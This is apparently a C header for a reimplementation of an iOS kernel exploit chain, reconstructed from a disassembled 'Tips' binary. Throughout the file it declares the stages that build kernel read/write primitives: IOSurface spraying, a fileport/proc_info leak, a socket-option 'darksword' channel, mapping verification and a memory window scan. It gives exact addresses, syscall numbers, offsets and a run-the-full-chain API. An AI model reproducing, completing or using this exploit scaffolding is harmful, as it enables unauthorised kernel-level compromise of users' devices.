//
//  ax_physrw_bootstrap.h
//  M011 step 0 — physrw bootstrap chain, host-portable core.
//
//  Reconstructed from Tips (base 0x100000000), orchestrator 0x10050b988.
//  Every stage below maps to one concrete VA in the original:
//
//    prefs (darksword)          0x10053c0b8   called at 0x10050c5d8
//    temp files x2              0x10050fa50   called at 0x10050c6dc / 0x10050c75c
//    surface A (0x8000)         0x100510ad8   called at 0x10050c8a8 / 0x10050c94c
//    surface B (1 GiB / 32 MiB) 0x10051135c   called at 0x10050c9e8 / 0x10050d338
//    leak (fileport + 336)      0x100511b20   called at 0x10050cb54 / 0x10050d548
//    OVERWRITE verify           0x1005117d4   called at 0x10050cdac / 0x10050d3a4
//    handle release             0x1005127e8   called at 0x10050cf68 / 0x10050d024 ...
//
//  Global block mirrored by ax_physrw_bootstrap_t (see the field comments).
//  The logic layer is pure C11: no Mach, BSD or Apple headers, all OS calls
//  arrive through ax_physrw_host_ops_t so the same code builds and runs on
//  Windows (host tests) and on iOS (ax_physrw_mach.c).
//
#ifndef AX_PHYSRW_BOOTSTRAP_H
#define AX_PHYSRW_BOOTSTRAP_H

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

#ifdef __cplusplus
extern "C" {
#endif

/* ------------------------------------------------------------------ */
/* Constants lifted from the original instruction stream               */
/* ------------------------------------------------------------------ */

/* 0x10050fa50: confstr(_CS_DARWIN_USER_TEMP_DIR, buf, 0x400) */
#define AX_PHYSRW_CS_DARWIN_USER_TEMP_DIR 0x10001
#define AX_PHYSRW_TEMP_PATH_MAX           0x400u

/* 0x1005117d4: pwritev page at +0x3f00, remap 0x8000, pread at +0x4000 */
#define AX_PHYSRW_VERIFY_WRITE_OFFSET     0x3f00ull
#define AX_PHYSRW_VERIFY_WRITE_LENGTH     0x1000ull
#define AX_PHYSRW_VERIFY_READ_OFFSET      0x4000ull
#define AX_PHYSRW_VERIFY_READ_LENGTH      0xf00ull
#define AX_PHYSRW_VERIFY_MAP_SIZE         0x8000ull
#define AX_PHYSRW_VERIFY_EXTRA_ATTEMPTS   0x64u    /* loop bound = last + 0x64 */
#define AX_PHYSRW_VERIFY_LOG_AT           0x1f4u   /* cmp x22, #0x1f4 diagnostic */

/* 0x10051135c: the two surface sizes the orchestrator feeds in */
#define AX_PHYSRW_SURFACE_A_SIZE          0x8000ull
#define AX_PHYSRW_SURFACE_B_SIZE_BIG      0x40000000ull
#define AX_PHYSRW_SURFACE_B_SIZE_SMALL    0x2000000ull

/* 0x10050c9a8 / 0x1005119d8: VM flags */
#define AX_PHYSRW_VM_FLAGS_ANYWHERE       9ull     /* 0x1 ANYWHERE | 0x8 PURGABLE */
#define AX_PHYSRW_VM_FLAGS_OVERWRITE      0x4000ull

/* 0x100511b20: socket(30, 2, 0x3a) + syscall(0x150, 6, pid, 3, port, buf, 0x400) */
#define AX_PHYSRW_SOCKET_DOMAIN           30
#define AX_PHYSRW_SOCKET_TYPE             2
#define AX_PHYSRW_SOCKET_PROTOCOL         0x3a
#define AX_PHYSRW_SYSCALL_PROC_INFO       0x150
#define AX_PHYSRW_PROC_INFO_CALL          6          /* PROC_INFO_CALL_PIDFILEPORTINFO */
#define AX_PHYSRW_PROC_INFO_FLAVOR        3          /* PROC_PIDFILEPORTVNPATHINFO */
#define AX_PHYSRW_PROC_INFO_SIZE          0x400u
#define AX_PHYSRW_PROC_INFO_PTR_OFFSET    0x110u     /* ldr x8, [x19, #0x110] */

/* 0x101062650 / 0x101072a88 / 0x101092a88 */
#define AX_PHYSRW_MAX_HANDLES             0x1000u
/* 0x101062668 / 0x101062670 (16-byte entries, idx < 0x1000) */
#define AX_PHYSRW_MAX_SURFACES            0x1000u

/* 0x101062440 / 0x101062640 — identity keys searched in the window.
 * 8 slots x 0x40 bytes. 0x100510918 stores up to 63 characters per slot
 * (strnlen cap 0x3f); the 15-character limit is the truncation point the
 * wrapper 0x100510850 uses for its extra prefix copy. */
#define AX_PHYSRW_KEY_SLOTS               8u
#define AX_PHYSRW_KEY_CAPACITY            0x40u
#define AX_PHYSRW_KEY_MAX_LENGTH          15u

/* 0x100511c30 — window scan. */
#define AX_PHYSRW_SCAN_SPAN               0xf00u   /* memmem length constant   */
#define AX_PHYSRW_SCAN_RETRIES            0x40u    /* map_verify retry bound   */
#define AX_PHYSRW_SCAN_WRITEBACK          0x14u    /* writeback loop bound     */
#define AX_PHYSRW_SCAN_SENTINEL           0x0000ffffffffffffull
#define AX_PHYSRW_SCAN_HIT_LOG            16u
#define AX_PHYSRW_SCAN_PAIR_OFFSET        0x78u    /* ldr x8,[entry,#0x78]     */

/* 0x1010d8f50 / 0x1010d8f5c — struct offsets the scan subtracts. */
#define AX_PHYSRW_OFF_STRUCT_A            0x20u
#define AX_PHYSRW_OFF_STRUCT_B            0x150u

/* Darksword socket channel: getsockopt/setsockopt(level 0x3a, optname 0x12). */
#define AX_PHYSRW_SO_LEVEL                0x3a
#define AX_PHYSRW_SO_OPTNAME              0x12
#define AX_PHYSRW_SO_OPTLEN               0x20u

/* 0x100511ffc progress heartbeat: p = clamp((cursor >> 10) / 3.0 * 0.08 +
 * 0.51, 0, 0.99), scaled by 1000 and compared against the previous value. */
#define AX_PHYSRW_PROGRESS_DIVISOR        3.0
#define AX_PHYSRW_PROGRESS_SLOPE          0.08
#define AX_PHYSRW_PROGRESS_FLOOR          0.51
#define AX_PHYSRW_PROGRESS_CEIL           0.99
#define AX_PHYSRW_PROGRESS_SCALE          1000.0

/* BSD constants the original passes straight through */
#define AX_PHYSRW_O_RDWR                  2
#define AX_PHYSRW_F_NOCACHE               0x30

/* ------------------------------------------------------------------ */
/* Status codes                                                        */
/* ------------------------------------------------------------------ */

typedef enum {
    AX_PHYSRW_OK = 0,
    AX_PHYSRW_ERR_ARG = -1,
    AX_PHYSRW_ERR_TEMP_PATH = -2,
    AX_PHYSRW_ERR_TEMP_OPEN = -3,
    AX_PHYSRW_ERR_SURFACE = -4,
    AX_PHYSRW_ERR_SURFACES_FULL = -5,
    AX_PHYSRW_ERR_MEM_ENTRY = -6,
    AX_PHYSRW_ERR_MAP = -7,
    AX_PHYSRW_ERR_PWRITEV = -8,
    AX_PHYSRW_ERR_VERIFY = -9,
    AX_PHYSRW_ERR_SOCKET = -10,
    AX_PHYSRW_ERR_FILEPORT = -11,
    AX_PHYSRW_ERR_HANDLES_FULL = -12,
    AX_PHYSRW_ERR_PREFS = -13,
    AX_PHYSRW_ERR_TEMP_CREATE = -14,
    AX_PHYSRW_ERR_KEY_INVALID = -15,
    AX_PHYSRW_ERR_KEYS_FULL = -16,
    AX_PHYSRW_ERR_SCAN = -17,
    AX_PHYSRW_ERR_SOCKOPT = -18
} ax_physrw_status_t;

/* ------------------------------------------------------------------ */
/* Host operation table — every OS call the chain performs             */
/* ------------------------------------------------------------------ */

typedef struct {
    /* BSD / libsystem */
    int      (*socket)(int domain, int type, int protocol);
    int      (*fileport_makeport)(int fd, uint32_t *port_out);
    int      (*close_fd)(int fd);
    int64_t  (*syscall6)(int64_t number, int64_t a1, int64_t a2, int64_t a3,
                         int64_t a4, int64_t a5, int64_t a6);
    int      (*confstr)(int name, char *buf, size_t len);
    uint32_t (*arc4random)(void);
    int      (*create_file)(const char *path);
    int      (*open_rdwr)(const char *path, int flags);
    int      (*remove_file)(const char *path);
    int      (*fcntl_set)(int fd, int cmd, int64_t arg);
    int      (*getpid)(void);
    int64_t  (*pwritev_one)(int fd, const void *src, uint64_t len, uint64_t offset);
    int64_t  (*pread)(int fd, void *dst, uint64_t len, uint64_t offset);
    int      (*usleep)(uint32_t usec);

    /* Mach */
    int      (*mach_make_memory_entry_64)(uint64_t *size_inout, uint64_t offset,
                                          uint32_t prot, uint32_t *object_out);
    int      (*mach_vm_map)(uint64_t *addr_inout, uint64_t size, uint64_t mask,
                            uint32_t flags, uint32_t object, uint64_t offset,
                            bool copy, uint32_t cur_prot, uint32_t max_prot,
                            uint32_t inheritance);
    int      (*mach_port_deallocate)(uint32_t port);

    /* IOSurface */
    void    *(*surface_create)(uint64_t size, uint64_t address, const char *region);
    void     (*surface_prefetch)(void *surface);
    void     (*surface_release)(void *surface);
    uint64_t (*surface_base_address)(void *surface);

    /* 0x100512750 / 0x1005127c8 — port -> fd, plus the socket option that
     * proves the fd is the darksword channel (level 0x3a, optname 0x12). */
    int      (*fileport_makefd)(uint32_t port);
    int      (*getsockopt_int)(int fd, int level, int optname, void *optval,
                               uint32_t *optlen);
    int      (*setsockopt_int)(int fd, int level, int optname,
                               const void *optval, uint32_t optlen);

    /* 0x1005124d8 pwrite + 0x1005124fc preadv, used by the write-back proof. */
    int64_t  (*pwrite)(int fd, const void *src, uint64_t len, uint64_t offset);
    int64_t  (*preadv_one)(int fd, void *dst, uint64_t len, uint64_t offset);

    /* 0x1010622d8 — progress callback, argument in [0, 1]. */
    void     (*progress)(double fraction);
} ax_physrw_host_ops_t;

/* ------------------------------------------------------------------ */
/* State — mirrors the original globals in 0x1010622d8..0x101092a88    */
/* ------------------------------------------------------------------ */

typedef struct {
    uint64_t size;   /* value handed to IOSurfaceAllocSize */
    void    *ref;    /* IOSurfaceRef                        */
} ax_physrw_surface_entry_t;

typedef struct {
    ax_physrw_host_ops_t ops;

    /* 0x1010622f0 — 8-byte canary, built from two arc4random draws.
     * 0x1010622f8 (the second canary) belongs to the window search stage
     * (0x100511c30) and is out of scope here. */
    uint64_t verify_pattern;

    /* 0x101062658 — byte; selects map size 0x8000 vs 0 for the remap */
    bool map_overwrite;

    /* 0x10106265c — memory entry port name returned by
     * mach_make_memory_entry_64, consumed by the OVERWRITE remap */
    uint32_t mem_object;

    /* 0x101062660 — base address of the mapped region */
    uint64_t map_base;

    /* 0x101072680 — iteration count of the last successful read-back */
    uint64_t verify_iterations;

    /* 0x101062650 — number of live entries in ports[]/ptrs[] */
    uint32_t handle_index;

    /* 0x101062350 / 0x101062354 — the two unlinked temp files.
     * Slot 0 is the one the verify step uses (0x100511950 loads 0x354). */
    int temp_fd[2];

    /* 0x101062370 / 0x101062378 — in-flight fd/arg words, cleared on a
     * successful verify (0x100511af8 stores xzr through the pointer). */
    uint64_t inflight_fd;
    uint64_t inflight_arg;

    /* 0x101062668 / 0x101062670 — {size, IOSurfaceRef} array */
    uint32_t surface_count;
    ax_physrw_surface_entry_t surfaces[AX_PHYSRW_MAX_SURFACES];

    /* 0x101072a88 — fileport names, one per successful leak */
    uint32_t ports[AX_PHYSRW_MAX_HANDLES];

    /* 0x101092a88 — u64 values read from proc_info +0x110
     * (inpcb->inp_gencnt; a marker, not a kernel pointer) */
    uint64_t ptrs[AX_PHYSRW_MAX_HANDLES];

    /* 0x101062440 / 0x101062640 — identity keys (8 x 0x40, <= 15 chars). */
    char     keys[AX_PHYSRW_KEY_SLOTS][AX_PHYSRW_KEY_CAPACITY];
    uint32_t key_count;

    /* 0x1010d8f50 / 0x1010d8f5c — struct offsets the scan subtracts. */
    uint32_t struct_off_a;
    uint32_t struct_off_b;

    /* 0x101062318 / 0x1010d8f48 / 0x1010d8f4c — produced by the scan. */
    uint64_t kread_base;
    int      kread_fd;
    int      kwrite_fd;

    /* 0x1010d2a90 / 0x1010d2a98 — hit log (written, never read upstream). */
    uint32_t scan_hits;
    uint64_t scan_hit_values[AX_PHYSRW_SCAN_HIT_LOG];

    /* 0x1010622e0 / 0x1010d2a88 — progress heartbeat state. */
    double   scan_progress;
    uint32_t scan_progress_ms;

    /* 0x101072688 — 0x400-byte proc_info output buffer */
    uint8_t proc_info_buf[AX_PHYSRW_PROC_INFO_SIZE];

    /* 0xf00-byte read-back buffer (calloc'd by the orchestrator at
     * 0x10050c888 / 0x10050c92c and passed as the third argument) */
    uint8_t verify_buf[AX_PHYSRW_VERIFY_READ_LENGTH];

    /* --- reimplementation-side bookkeeping, absent from the original --- */
    int64_t  last_syscall_ret;     /* original ignores the syscall result */
    int64_t  last_pread_ret;       /* original ignores the pread result   */
    uint32_t verify_extra;         /* loop bound delta, original 0x64     */
    uint32_t verify_log_at;        /* diagnostic threshold, original 0x1f4 */
    uint32_t verify_max_attempts;  /* 0 = use the formula; >0 = floor     */
    uint32_t verify_log_hits;      /* how often the 0x1f4 diagnostic fired */
} ax_physrw_bootstrap_t;

/* prefs stage hook: return AX_PHYSRW_OK to continue. */
typedef ax_physrw_status_t (*ax_physrw_prefs_hook_t)(void *ctx,
                                                     ax_physrw_bootstrap_t *st);

/* ------------------------------------------------------------------ */
/* API                                                                 */
/* ------------------------------------------------------------------ */

/* Zeroes the state, stores the ops table, seeds verify_pattern. */
void ax_physrw_bootstrap_init(ax_physrw_bootstrap_t *st,
                              const ax_physrw_host_ops_t *ops);

/* 0x10050fa50 — two confstr paths, 0x10051070c(path) creates each file
 * (fopen "w" + setvbuf), then open(O_RDWR), remove(), F_NOCACHE. */
ax_physrw_status_t ax_physrw_temp_files(ax_physrw_bootstrap_t *st);

/* 0x100510ad8 — 0x8000 IOSurface in "PurpleGfxMem", memory entry, map anywhere. */
ax_physrw_status_t ax_physrw_surface_a(ax_physrw_bootstrap_t *st);

/* 0x10051135c — IOSurface at (size, address), prefetch, append to surfaces[]. */
ax_physrw_status_t ax_physrw_surface_b(ax_physrw_bootstrap_t *st, uint64_t size,
                                       uint64_t address);

/* 0x1005117d4 — pwritev probe page, OVERWRITE remap, pread read-back loop. */
ax_physrw_status_t ax_physrw_verify_map(ax_physrw_bootstrap_t *st);

/* 0x100511b20 — socket(30,2,0x3a) -> fileport_makeport -> syscall(336,...). */
ax_physrw_status_t ax_physrw_leak(ax_physrw_bootstrap_t *st);

/* 0x100510850 — insert(key); if strnlen(key, 0x3f) > 15 also insert the
 * 15-byte prefix.  So 1..15 bytes occupy one slot, longer keys occupy two.
 * Rejections come from 0x100510918: NULL / empty / zero-length / duplicate
 * (silent no-op) / table full (count > 7).  Returns AX_PHYSRW_ERR_KEY_INVALID
 * when nothing was stored, AX_PHYSRW_ERR_KEYS_FULL when the table was full. */
ax_physrw_status_t ax_physrw_key_register(ax_physrw_bootstrap_t *st,
                                          const char *key);

/* 0x100511c30 — window scan. fd/off select the temp file window that
 * map_verify refreshes. Both buffers hold AX_PHYSRW_SCAN_SPAN bytes:
 * window is the read-back/search buffer (x2), scratch is the write-back
 * source the original memcpy's the window into (x3).
 * On success sets kread_base (0x101062318), kread_fd (0x1010d8f48) and
 * kwrite_fd (0x1010d8f4c). */
ax_physrw_status_t ax_physrw_scan_window(ax_physrw_bootstrap_t *st, int fd,
                                         uint64_t off, uint8_t *window,
                                         uint8_t *scratch);

/* Interleaved order copied from the orchestrator call sites:
 *   prefs 0x10050c5d8
 *   temp x2 0x10050c6dc / 0x10050c75c
 *   surface A 0x10050c8a8 / 0x10050c94c
 *   surface B (big) 0x10050c9e8
 *   leak 0x10050cb54
 *   surface B (small) 0x10050cd68
 *   verify 0x10050cdac
 *   scan 0x10050cde0   <- run_full only
 *   release 0x10050cf68 / 0x10050d024
 * On any failure the whole state is rolled back. */
ax_physrw_status_t ax_physrw_bootstrap_run(ax_physrw_bootstrap_t *st,
                                           ax_physrw_prefs_hook_t prefs,
                                           void *ctx);

/* run() plus the window search (0x100511c30) and the port release
 * (0x1005127e8).  window/scratch are AX_PHYSRW_SCAN_SPAN bytes each. */
ax_physrw_status_t ax_physrw_bootstrap_run_full(ax_physrw_bootstrap_t *st,
                                                ax_physrw_prefs_hook_t prefs,
                                                void *ctx, int window_fd,
                                                uint64_t window_off,
                                                uint8_t *window,
                                                uint8_t *scratch);

/* Exact mirror of 0x1005127e8: walk ports[0 .. 0x101062650) and
 * mach_port_deallocate each name, then zero the count.  Idempotent; it does
 * NOT touch fds, surfaces or the mapping (the original does not either). */
void ax_physrw_release_ports(ax_physrw_bootstrap_t *st);

/* Reimplementation-side teardown for host runs / rollback: release_ports()
 * plus closing the two temp files and releasing every IOSurface.  The
 * original splits these across the orchestrator, not 0x1005127e8. */
void ax_physrw_bootstrap_release(ax_physrw_bootstrap_t *st);

/* Stable name for logging; never NULL. */
const char *ax_physrw_status_name(ax_physrw_status_t status);

#if defined(__APPLE__)
/* Populated table backed by libsystem / Mach / IOSurface (ax_physrw_mach.c). */
const ax_physrw_host_ops_t *ax_physrw_platform_ops(void);
#endif

#ifdef __cplusplus
}
#endif

#endif /* AX_PHYSRW_BOOTSTRAP_H */
